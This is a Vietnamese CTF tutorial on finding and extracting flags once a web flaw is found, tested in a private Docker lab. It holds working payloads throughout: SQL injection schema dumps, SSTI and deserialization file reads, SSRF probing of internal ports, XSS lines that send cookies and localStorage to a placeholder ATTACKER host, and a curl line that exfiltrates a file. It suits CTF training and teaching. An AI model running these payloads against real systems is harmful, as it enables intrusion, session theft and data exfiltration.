# Tìm và lấy flag

Tìm ra lỗ hổng mới là đi được nửa đường. Những payload thử như `id`, `{{7*7}}` hay `alert(1)` chỉ chứng minh là có lỗi, còn điểm thì nằm ở flag. Trang này gom lại hai việc còn lại: **dò** xem flag nằm ở đâu, rồi **lấy** nó ra, theo đúng thứ bạn đang có trong tay và đúng cách trang chịu phản hồi.

![Từ lỗ hổng tới flag: dò trước, lấy sau](hinh-anh/tim-va-lay-flag.svg)

> **Môi trường đã chạy thử:** một lab Docker dựng riêng, giấu flag thật ở hơn chục chỗ khác nhau: tệp ở thư mục gốc, tệp tên ngẫu nhiên, tệp được gắn từ ngoài vào container, biến môi trường, cấu hình ứng dụng, mã nguồn PHP không in gì ra trang, database và schema khác, trường ẩn và collection khác của MongoDB, khoá Redis, dịch vụ nội bộ chỉ nghe ở `127.0.0.1`, cookie và `localStorage` của bot. Phần mềm: PHP 8.3 với Apache (`/bin/sh` là dash), Twig 3.31, Smarty 4.6 và 5.9, Python 3.12 với Flask 3.1, Jinja2 3.1, Mako 1.4 và pickle, Node.js 22 với Express 4.22, EJS 7.0, Nunjucks 3.2, Pug 3.0 và node-serialize 0.0.4, Ruby 3.4, Java 21, MariaDB 10.11, PostgreSQL 16, SQLite 3.46, MongoDB 8.3, Redis 6.2, Chromium. Mọi payload trên trang đều đã lấy ra flag thật trong lab, chỗ nào chưa thử sẽ ghi rõ.

## Mục lục

- [Flag thường nằm ở đâu](#flag-thường-nằm-ở-đâu)
- [Bạn đang có gì trong tay](#bạn-đang-có-gì-trong-tay)
- [Chạy được lệnh shell](#chạy-được-lệnh-shell)
- [Chạy được mã của ngôn ngữ](#chạy-được-mã-của-ngôn-ngữ)
- [Chỉ đọc được tệp](#chỉ-đọc-được-tệp)
- [Chỉ truy vấn được cơ sở dữ liệu](#chỉ-truy-vấn-được-cơ-sở-dữ-liệu)
- [Gửi được request từ phía server](#gửi-được-request-từ-phía-server)
- [Chạy được JavaScript trên trình duyệt của bot](#chạy-được-javascript-trên-trình-duyệt-của-bot)
- [Sửa được token hay cookie phiên](#sửa-được-token-hay-cookie-phiên)
- [Đưa flag ra khi trang không in kết quả](#đưa-flag-ra-khi-trang-không-in-kết-quả)
- [Những cái bẫy làm bạn tưởng payload hỏng](#những-cái-bẫy-làm-bạn-tưởng-payload-hỏng)
- [Thứ tự nên thử](#thứ-tự-nên-thử)

## Flag thường nằm ở đâu

Trước khi gửi payload, hãy hình dung ban tổ chức đã cất flag ở đâu. Mỗi chỗ cất có một cách dò riêng:

| Chỗ cất | Ví dụ | Cách dò nhanh nhất |
|---|---|---|
| Tệp ở thư mục gốc | `/flag`, `/flag.txt` | Đọc thẳng theo tên |
| Tệp tên ngẫu nhiên | `/flag_7c1e9a2b.txt` | Liệt kê thư mục: `ls -la /`, `glob('/*flag*')`. Chỉ đọc được tệp thì không đoán nổi tên, phải tìm chỗ liệt kê được thư mục |
| Tệp gắn từ ngoài vào container | Khai báo `volumes` trong `docker-compose.yml` | Đọc `/proc/self/mountinfo`, đường dẫn tệp hiện nguyên văn |
| Biến môi trường | `FLAG=...` | `env`, `os.environ`, `process.env`, `/proc/self/environ` |
| Cấu hình ứng dụng | `app.config['FLAG']` của Flask, tệp `.env` | `{{config}}` khi có SSTI, đọc `config.py`, `.env` |
| Mã nguồn | `$flag = '...'` trong một tệp PHP không in gì ra trang | `php://filter` để đọc mã, `grep -r` khi có shell |
| Cơ sở dữ liệu | Bảng ở database khác, schema khác, mật khẩu admin | Liệt kê mọi bảng nằm ngoài phần hệ thống |
| MongoDB | Trường ẩn của admin, collection khác | `Object.keys(this)`, `$lookup`, `$unionWith` |
| Redis | Khoá `flag` | `KEYS *` rồi `GET`, qua SSRF |
| Dịch vụ nội bộ | `http://127.0.0.1:8080/flag.php` | SSRF, đọc `/proc/net/tcp` để biết cổng |
| Trình duyệt của bot | Cookie, `localStorage`, trang `/admin` | XSS |
| Chỉ root đọc được | `/flag` quyền `400` kèm chương trình `/readflag` | Xem [Khi flag chỉ root mới đọc được](06-Sau-Khi-Co-RCE.md#khi-flag-chỉ-root-mới-đọc-được) |

## Bạn đang có gì trong tay

Cách dò phụ thuộc vào quyền bạn đang nắm. Tìm dòng hợp với mình rồi nhảy tới mục tương ứng:

| Bạn đang có | Thường đến từ | Đọc mục |
|---|---|---|
| Chạy được lệnh shell | Command Injection, webshell qua File Upload, LFI lên RCE | [Chạy được lệnh shell](#chạy-được-lệnh-shell) |
| Chạy được mã Python, PHP, Node.js, Ruby, Java | SSTI, Insecure Deserialization | [Chạy được mã của ngôn ngữ](#chạy-được-mã-của-ngôn-ngữ) |
| Chỉ đọc được tệp | Path Traversal, LFI, symlink trong tệp nén | [Chỉ đọc được tệp](#chỉ-đọc-được-tệp) |
| Chỉ truy vấn được cơ sở dữ liệu | SQL Injection, NoSQL Injection | [Chỉ truy vấn được cơ sở dữ liệu](#chỉ-truy-vấn-được-cơ-sở-dữ-liệu) |
| Gửi được request từ phía server | SSRF | [Gửi được request từ phía server](#gửi-được-request-từ-phía-server) |
| Chạy được JavaScript trên trình duyệt người khác | XSS | [Chạy được JavaScript trên trình duyệt của bot](#chạy-được-javascript-trên-trình-duyệt-của-bot) |
| Sửa được dữ liệu phiên đăng nhập | JWT, cookie Flask, đối tượng serialize | [Sửa được token hay cookie phiên](#sửa-được-token-hay-cookie-phiên) |

## Chạy được lệnh shell

**Dò.** Một lệnh trả lời luôn bốn câu hỏi: thư mục gốc có gì, biến môi trường có flag không, các tệp tên có chữ flag chứa gì, và flag còn nằm ở đâu nữa:

```bash
ls -la /; env | grep -i flag; head -n 50 /flag* /app/*flag* 2>/dev/null; find / -maxdepth 4 -iname '*flag*' 2>/dev/null | grep -v -e ^/proc -e ^/sys -e ^/usr
```

Kết quả thử (trích):

```text
FLAG=FLAG{p2h_php_bien_moi_truong}
==> /flag.txt <==
FLAG{p2h_php_tep_goc}

==> /flag_7c1e9a2b.txt <==
FLAG{p2h_php_ten_ngau_nhien}
...
/var/www/html/flag.php
/internal/flag.php
```

- `head -n 50` gặp nhiều tệp sẽ in tên từng tệp (`==> /flag.txt <==`) trước nội dung. Bạn biết ngay flag nào nằm ở tệp nào, điều mà `cat` không làm được.
- `find` không lọc trả về cả đống dòng rác như `/usr/include/...` hay `/proc/kpageflags`. Phần `grep -v` bỏ ba thư mục đó, kết quả thử chỉ còn đúng các tệp đáng xem. Nhờ vậy lộ ra cả `/internal/flag.php` của một dịch vụ nội bộ.
- `env | grep -i flag` có thể lẫn vài biến như `PHP_CFLAGS`, cứ bỏ qua.

Không có tệp nào tên chứa chữ flag thì tìm theo **nội dung**, có giới hạn thư mục để khỏi quét cả ổ đĩa:

```bash
grep -rIl 'FLAG{' /app /srv /home /var/www /opt /tmp 2>/dev/null
```

Thay `FLAG{` bằng định dạng flag của giải. Lệnh này tìm ra một tệp PHP chỉ gán flag vào biến mà không in ra trang, thứ mà dò theo tên không bao giờ thấy.

**Lấy.** Thấy kết quả thì `cat /flag*` là xong. Khi trang chỉ in một dòng, khi bị lọc, khi chạy mù, xem bộ payload đầy đủ và script dò từng ký tự ở [Command Injection: Lấy flag](../Command-Injection/README.md#lấy-flag).

## Chạy được mã của ngôn ngữ

Qua SSTI hay deserialization, bạn chạy được mã Python, PHP, JavaScript... nhưng có khi hàm chạy lệnh bị chặn, hoặc bạn không muốn phụ thuộc vào shell. Không sao, dò và đọc flag hoàn toàn bằng hàm của ngôn ngữ:

| Ngôn ngữ | Đọc mọi tệp có chữ flag ở thư mục gốc | Biến môi trường có chữ flag |
|---|---|---|
| Python | `[(f, open(f).read()) for f in __import__('glob').glob('/*flag*')]` | `{k: v for k, v in __import__('os').environ.items() if 'flag' in k.lower()}` |
| Node.js | `require('fs').readdirSync('/').filter(f => /flag/i.test(f)).map(f => f + ': ' + require('fs').readFileSync('/' + f, 'utf8')).join()` | `JSON.stringify(Object.entries(process.env).filter(([k]) => /flag/i.test(k)))` |
| PHP | `foreach (glob('/*flag*') as $f) echo $f, ': ', file_get_contents($f);` | `print_r(array_filter(getenv(), fn($k) => stripos($k, 'flag') !== false, ARRAY_FILTER_USE_KEY));` |
| Ruby | `Dir.glob('/*flag*').map { \|f\| f + ': ' + File.read(f) }.join` | `ENV.select { \|k, _\| k =~ /flag/i }` |
| Java | `Runtime.getRuntime().exec("sh -c cat${IFS}/flag*")` | `System.getenv()` |

Mỗi dòng đều đã chạy. Vài lưu ý khi đặt vào từng chỗ:

- **Jinja2 không có list comprehension**, dòng Python ở trên chỉ dùng được với Mako, Tornado, pickle. Với Jinja2 hãy dùng vòng lặp, xem [SSTI: Lấy flag](../Server-Side-Template-Injection/README.md#lấy-flag).
- **Template Node.js thường không có `require`**, thay bằng `process.mainModule.require`. Trong node-serialize thì `require` có sẵn.
- **Java `Runtime.exec(String)` không qua shell**, nên `cat /flag*` báo lỗi không tìm thấy tệp `/flag*`. Cụm `sh -c cat${IFS}/flag*` khiến Java tách ra đúng ba phần, rồi shell tự thay `${IFS}` bằng dấu cách và mở rộng dấu `*` (đã thử với Java 21).

Các cú pháp riêng cho từng engine và từng định dạng serialize nằm ở [SSTI: Lấy flag](../Server-Side-Template-Injection/README.md#lấy-flag) và [Insecure Deserialization: Lấy flag](../Insecure-Deserialization/README.md#lấy-flag).

## Chỉ đọc được tệp

Không liệt kê được thư mục thì bạn đọc "mò" theo thứ tự từ rẻ đến đắt:

1. **Tên quen thuộc:** `/flag`, `/flag.txt`, `/app/flag.txt`, `/home/ctf/flag.txt`, `/proc/self/cwd/flag.txt`.
2. **Biến môi trường:** `/proc/self/environ`. Với Apache và mod_php, tệp này trả `Permission denied` (đã thử), vì tiến trình khởi động bằng root rồi mới hạ quyền.
3. **Bảng gắn kết:** `/proc/self/mountinfo`. Tệp flag được gắn từ ngoài vào container hiện nguyên đường dẫn ở cột thứ năm, kể cả khi tên là chuỗi ngẫu nhiên (đã thử).
4. **Cách ứng dụng được khởi động:** `/proc/self/cmdline`, rồi các script quen tên như `/start.sh`, `/entrypoint.sh`, `/docker-entrypoint.sh`. Khi thử, `/start.sh` để lộ luôn một dịch vụ nội bộ đang chạy ở `127.0.0.1:8080`. Đọc lần lượt `/proc/1/cmdline` đến `/proc/50/cmdline` cũng ra đúng tiến trình đó (PID 7 trên lab).
5. **Mã nguồn:** `/proc/self/cwd/app.py`, hoặc `php://filter/convert.base64-encode/resource=index.php` với PHP (bỏ đuôi `.php` nếu ứng dụng tự nối thêm). Mã nguồn thường chỉ thẳng flag nằm ở đâu.
6. **Tệp đi kèm mã nguồn:** `Dockerfile`, `docker-compose.yml`, `.env`.

**Có cách liệt kê thư mục không?** Có, nếu thứ đọc tệp là curl hoặc Java. Kết quả thử với `file:///`:

| Thứ đọc tệp | Trỏ vào thư mục `/` |
|---|---|
| PHP `curl_exec`, lệnh `curl` | **Trả về danh sách tệp**, lộ luôn tệp flag tên ngẫu nhiên |
| Java `new URL("file:///")` | **Trả về danh sách tệp** |
| PHP `file_get_contents`, `include` | Thất bại |
| Python `urllib` | Lỗi `Is a directory` |

Vẫn không thấy flag thì phải lên RCE: [Từ LFI lên RCE](../Path-Traversal-LFI/LFI-Len-RCE.md), trong đó chuỗi filter của PHP chạy được lệnh mà không cần tải tệp nào lên. Chi tiết ở [Path Traversal và LFI: Lấy flag](../Path-Traversal-LFI/README.md#lấy-flag).

## Chỉ truy vấn được cơ sở dữ liệu

Sai lầm hay gặp nhất là chỉ liệt kê bảng của `database()` hiện tại. Flag rất hay nằm ở **database khác** (MySQL) hay **schema khác** (PostgreSQL). Hãy liệt kê mọi thứ nằm ngoài phần hệ thống, cả bảng lẫn cột trong một lần (UNION hai cột):

**MySQL, MariaDB:**

```text
x' UNION SELECT GROUP_CONCAT(table_schema,'.',table_name,'.',column_name SEPARATOR ' | '),2 FROM information_schema.columns WHERE table_schema NOT IN ('mysql','information_schema','performance_schema','sys')-- -
```

**PostgreSQL:**

```text
x' UNION SELECT string_agg(table_schema||'.'||table_name||'.'||column_name, ' | '),NULL FROM information_schema.columns WHERE table_schema NOT IN ('pg_catalog','information_schema')-- -
```

**SQLite:**

```text
x' UNION SELECT group_concat(m.name||'.'||p.name,' | '),NULL FROM sqlite_master m JOIN pragma_table_info(m.name) p WHERE m.type='table'-- -
```

Kết quả thử với MariaDB: `secret.flag_9f2c.gia_tri | shop.products.name | ...`. Bảng flag nằm ở database `secret`, không phải database của ứng dụng. Đọc nó bằng tên đầy đủ `database.bảng`:

```text
x' UNION SELECT GROUP_CONCAT(gia_tri),2 FROM secret.flag_9f2c-- -
```

Trang không in kết quả, chỉ in lỗi, hay chỉ khác nhau đúng/sai: bộ payload theo từng trường hợp, đọc tệp, chạy lệnh và script dò trọn gói (bảng, rồi cột, rồi dữ liệu) nằm ở [SQL Injection: Lấy flag](../SQL-Injection/README.md#lấy-flag). Với MongoDB, xem [NoSQL Injection: Lấy flag](../NoSQL-Injection/README.md#lấy-flag).

## Gửi được request từ phía server

SSRF cho bạn đứng "bên trong" server. Dò theo ba bước (đã thử với PHP `curl_exec`):

1. **Xem máy có gì:** `file:///` liệt kê thư mục gốc, `file:///flag.txt` đọc thẳng.
2. **Xem máy đang nghe cổng nào:** `file:///proc/net/tcp`. Cột `local_address` viết dạng hex, ví dụ `0100007F:1F90` là `127.0.0.1:8080`. Thêm `file:///etc/hosts` (IP của chính máy, từ đó biết dải mạng) và `file:///proc/net/arp` (IP các container hàng xóm vừa liên lạc). Docker Compose cho container gọi nhau bằng tên dịch vụ, nên đoán thẳng `redis`, `db`, `api`, `internal`.
3. **Gõ cửa từng dịch vụ:** `http://127.0.0.1:8080/` trả về `Trang quan tri noi bo: /flag.php, /api.php`, và `http://127.0.0.1:8080/flag.php` trả flag.

API nội bộ chỉ nhận POST, Redis cất flag trong một khoá: xem payload `gopher://`, `dict://` và script sinh URL ở [SSRF: Lấy flag](../SSRF/README.md#lấy-flag).

## Chạy được JavaScript trên trình duyệt của bot

Flag nằm trên trình duyệt của bot ở bốn dạng. Payload cho từng dạng, đều đã thử trên Chromium:

| Flag nằm ở | Payload gửi về `ATTACKER` |
|---|---|
| Cookie thường | `<script>fetch('https://ATTACKER/?d='+encodeURIComponent(document.cookie))</script>` |
| Trang chỉ admin xem được (cookie phiên có `HttpOnly`) | `<script>fetch('/admin').then(r=>r.text()).then(t=>fetch('https://ATTACKER/',{method:'POST',body:t}))</script>` |
| Cookie chỉ gửi cho một đường dẫn (`Path=/admin`) | Mở đường dẫn đó trong iframe rồi đọc cookie của iframe, xem [XSS: Lấy flag](../XSS/README.md#lấy-flag) |
| `localStorage` | `<script>fetch('https://ATTACKER/?d='+encodeURIComponent(JSON.stringify(localStorage)))</script>` |

Trang có CSP chặn `fetch` ra ngoài, hay bot không ra được Internet: xem [XSS: Lấy flag](../XSS/README.md#lấy-flag).

## Sửa được token hay cookie phiên

Đây là nhóm "không cần đọc tệp nào". Bạn tự cấp quyền admin cho mình, rồi mở trang mà chỉ admin mới thấy flag:

- **JWT:** sửa `"role":"user"` thành `"role":"admin"`, ký lại bằng một trong các lỗi của server (`alg: none`, khoá yếu, `kid`, nhầm thuật toán, `jwk`), rồi gửi token tới trang quản trị. Script làm trọn chuỗi này nằm ở [JWT: Lấy flag](../JWT/README.md#lấy-flag).
- **Cookie Flask:** bẻ `SECRET_KEY` offline, ký lại `{"user": "admin"}`. Xem [JWT: Lấy flag](../JWT/README.md#lấy-flag).
- **Đối tượng PHP serialize:** đổi `b:0` thành `b:1` ở thuộc tính `isAdmin`. Xem [Insecure Deserialization: Lấy flag](../Insecure-Deserialization/README.md#lấy-flag).

Trường quyền không phải lúc nào cũng tên `role`. Hãy giải mã token, cookie của bạn trước, tìm những trường như `admin`, `isAdmin`, `is_admin`, `user`, `sub`, `level`.

## Đưa flag ra khi trang không in kết quả

Đã chạy được payload, đã biết flag nằm đâu, nhưng trang không chịu in ra. Chọn kênh theo những gì trang còn cho bạn thấy:

| Trang cho bạn thấy | Làm gì | Ví dụ đã thử |
|---|---|---|
| Chỉ một dòng | Gộp nhiều dòng thành một | `cat /flag* \| tr '\n' ' '` |
| Thông báo lỗi | Nhét flag vào thông báo lỗi | Jinja2 `int(...)`, MySQL `extractvalue`, PostgreSQL `CAST(... AS int)`, SQLite `json_extract` |
| Hai trạng thái khác nhau | Hỏi đúng/sai từng ký tự | Script dò của [Command Injection](../Command-Injection/README.md#lấy-flag), [SQL Injection](../SQL-Injection/README.md#lấy-flag), [NoSQL Injection](../NoSQL-Injection/README.md#lấy-flag) |
| Không gì cả, nhưng đo được thời gian | Chờ 1 giây khi điều kiện đúng | `[ "$(cut -c1 /flag.txt)" = F ] && sleep 1` |
| Không gì cả, server ra được Internet | Gửi ra ngoài | `curl -s http://ATTACKER/$(base64 -w0 /flag.txt)` |
| Không gì cả, server không ra được Internet | Ghi vào chỗ đọc được qua web | `cat /flag* > /var/www/html/k9x2.txt`, rồi mở `/k9x2.txt` |

Lý thuyết của từng kênh và máy nhận dữ liệu mẫu nằm ở [Đưa dữ liệu ra ngoài](05-Dua-Du-Lieu-Ra-Ngoai.md).

## Những cái bẫy làm bạn tưởng payload hỏng

Mỗi bẫy dưới đây đều gặp thật khi chạy thử, và đều làm payload đúng trông như sai:

1. **Phần đuôi của lệnh gốc đè lên chuyển hướng của bạn.** Ứng dụng chạy `getent hosts $ip >/dev/null 2>&1`, bạn chèn `;cat /flag* > /var/www/html/k9x2.txt`. Câu lệnh cuối cùng thành `cat /flag* > /var/www/html/k9x2.txt >/dev/null 2>&1`. Chuyển hướng đứng sau thắng, tệp tạo ra rỗng tuếch. Cách chữa: kết thúc payload bằng ` #` để biến phần đuôi thành chú thích (gõ trong URL thì viết `%23`). Tương tự, `2>/dev/null` của bạn mất tác dụng nếu ứng dụng nối thêm ` 2>&1`.
2. **dash không mở rộng dấu `*` sau `<`.** `tac</f*` không in gì vì dash đi tìm tệp tên đúng là `/f*`. Dùng `tac${IFS}/f*`, hoặc ghi đủ tên tệp sau `<`.
3. **`exec()` của PHP chỉ trả dòng cuối.** `cat /flag*` với ba tệp chỉ hiện flag cuối cùng. Gộp lại bằng `| tr '\n' ' '` hoặc `| base64 -w0`. Ngược lại, `{system(...)}` của Smarty in dòng cuối hai lần, vì nó in cả kết quả lệnh lẫn giá trị trả về của `system()`. Đừng tưởng có hai flag giống nhau.
4. **`curl -d @tệp` xoá dấu xuống dòng.** Gửi nhiều flag cùng lúc thì chúng dính vào nhau. Dùng `--data-binary @-` để giữ nguyên.
5. **Thông báo lỗi cắt bớt dữ liệu.** `extractvalue` của MariaDB chỉ in khoảng 30 ký tự, flag dài bị cụt thành `...rat_d...`. Lấy từng đoạn bằng `SUBSTRING(...,1,30)`, `SUBSTRING(...,31,30)`.
6. **Điều kiện `AND` gắn vào dòng không tồn tại thì không bao giờ được tính.** `x' AND json_extract(...)` không gây lỗi vì không có sản phẩm nào tên `x`, cơ sở dữ liệu khỏi cần tính vế sau. Dùng một giá trị có thật (`Ao thun' AND ...`), đặt vào `UNION SELECT`, hoặc (với PostgreSQL) bọc trong `(SELECT ...)` để biểu thức được tính đúng một lần.
7. **`cut -c` đọc theo từng dòng.** Tệp nhiều dòng thì `cut -c5` trả về ký tự thứ năm của mỗi dòng, phép so sánh hỏng. Dò từng ký tự của cả tệp bằng `head -c 5 /flag.txt | tail -c 1`.
8. **`LOAD_FILE` đọc tệp trên máy cơ sở dữ liệu.** Trong Docker, MySQL thường chạy ở container riêng, nên `LOAD_FILE('/flag.txt')` trả về tệp của container cơ sở dữ liệu chứ không phải của web. Kết quả thử cho ra một flag khác hẳn flag của ứng dụng web.

## Thứ tự nên thử

Từ rẻ đến đắt, dừng lại ngay khi thấy flag:

1. Đọc thẳng theo tên quen thuộc: `/flag`, `/flag.txt`, `/app/flag.txt`.
2. Liệt kê: thư mục gốc, bảng ngoài phần hệ thống, khoá Redis, trường của bản ghi.
3. Biến môi trường và cấu hình ứng dụng.
4. Mã nguồn, script khởi động, `Dockerfile`: chúng chỉ thẳng chỗ cất flag.
5. Dịch vụ nội bộ: cổng chỉ nghe ở `127.0.0.1`, trang quản trị nội bộ.
6. Chỉ khi các bước trên bế tắc mới dò từng ký tự. Mỗi ký tự tốn khoảng 7 request, giữ nhịp chậm (khoảng 0,2 giây giữa hai request) để không làm phiền server của mọi người.

Xong việc thì dọn dẹp: xoá tệp bạn đã ghi vào thư mục web, xoá bảng bạn đã tạo trong cơ sở dữ liệu. Người chơi sau bạn không nên nhặt được flag từ "dấu chân" của bạn.
